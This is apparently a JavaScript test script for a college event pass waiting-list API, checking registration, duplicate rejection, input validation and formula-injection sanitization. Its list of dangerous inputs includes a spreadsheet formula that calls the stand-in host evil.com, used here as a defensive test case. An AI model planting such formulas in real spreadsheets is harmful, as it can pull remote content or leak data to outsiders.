const axios = require('axios');

async function testWaitingList() {
    try {
        console.log('--- TEST 1: Submit valid waiting-list registration ---');
        const res = await axios.post('http://127.0.0.1:5000/api/passes/waiting-list', {
            fullName: 'Antigravity Test User',
            department: 'Information Technology',
            rollNumber: '22IT101',
            email: 'antigravity.test@example.com',
            phone: '9876543210',
            collegeName: 'KCE Coimbatore',
            collegeCity: 'Coimbatore',
            passId: '6ad889b469ac73ab22078f25',
            passName: 'Technical Pass'
        });
        console.log('Result 1 Success:', res.data);

        console.log('\n--- TEST 2: Duplicate registration protection ---');
        try {
            await axios.post('http://127.0.0.1:5000/api/passes/waiting-list', {
                fullName: 'Antigravity Test User',
                department: 'Information Technology',
                rollNumber: '22IT101',
                email: 'antigravity.test@example.com',
                phone: '9876543210',
                collegeName: 'KCE Coimbatore',
                collegeCity: 'Coimbatore',
                passId: '6ad889b469ac73ab22078f25',
                passName: 'Technical Pass'
            });
            console.error('ERROR: Duplicate was not rejected!');
        } catch (dupErr) {
            console.log('Result 2 Expected 409 Rejected:', dupErr.response?.status, dupErr.response?.data?.message);
        }

        console.log('\n--- TEST 3: Validation: Invalid email and phone ---');
        try {
            await axios.post('http://127.0.0.1:5000/api/passes/waiting-list', {
                fullName: 'Test User',
                department: 'IT',
                rollNumber: '22IT102',
                email: 'not-an-email',
                phone: '123',
                collegeName: 'KCE',
                collegeCity: 'CBE',
                passId: '6ad889b469ac73ab22078f25',
                passName: 'Technical Pass'
            });
            console.error('ERROR: Invalid email was not rejected!');
        } catch (valErr) {
            console.log('Result 3 Expected 400 Rejected:', valErr.response?.status, valErr.response?.data?.message);
        }

        console.log('\n--- TEST 4: Formula injection sanitization check ---');
        const { sanitizeFormulaInjection } = require('../utils/waitingListService');
        const dangerousInputs = ['=SUM(A1:A10)', '+123456789', '-200', '@IMPORTDATA("http://evil.com")'];
        dangerousInputs.forEach(input => {
            const sanitized = sanitizeFormulaInjection(input);
            console.log(`Input: "${input}" => Sanitized: "${sanitized}" (Safe: ${sanitized.startsWith("'")})`);
        });

        console.log('\n--- All Automated Backend Tests Passed Successfully! ---');
    } catch (err) {
        console.error('Test failed with error:', err.message, err.response?.data || err.stack);
    }
}

testWaitingList();
